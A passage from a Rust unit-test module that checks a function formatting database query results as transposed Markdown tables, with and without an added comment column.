            rows: vec![vec![json!(1), json!("Ada")], vec![json!(2), json!("Bob")]],
        };
        let comments =
            MarkdownColumnComments { label: "Comment".into(), values: vec![Some("primary key".into()), None] };
        let md = format_transposed_markdown_with_comments(&data, "Field", "Record", Some(&comments));
        assert!(md.contains("| Field | Comment | Record 1 | Record 2 |"), "{md}");
        assert!(md.contains("| id | primary key | 1 | 2 |"), "{md}");
        assert!(md.contains("| name |  | Ada | Bob |"), "{md}");
    }

    #[test]
    fn transposed_markdown_without_comments_keeps_two_columns() {
        let data = QueryResultTextExportData { title: None, columns: vec!["id".into()], rows: vec![vec![json!(1)]] };
        let md = format_transposed_markdown_with_comments(&data, "Field", "Record", None);
        assert!(md.contains("| Field | Record |"), "{md}");
        assert!(md.contains("| id | 1 |"), "{md}");
        assert!(!md.contains("| Comment |"), "{md}");
    }
}
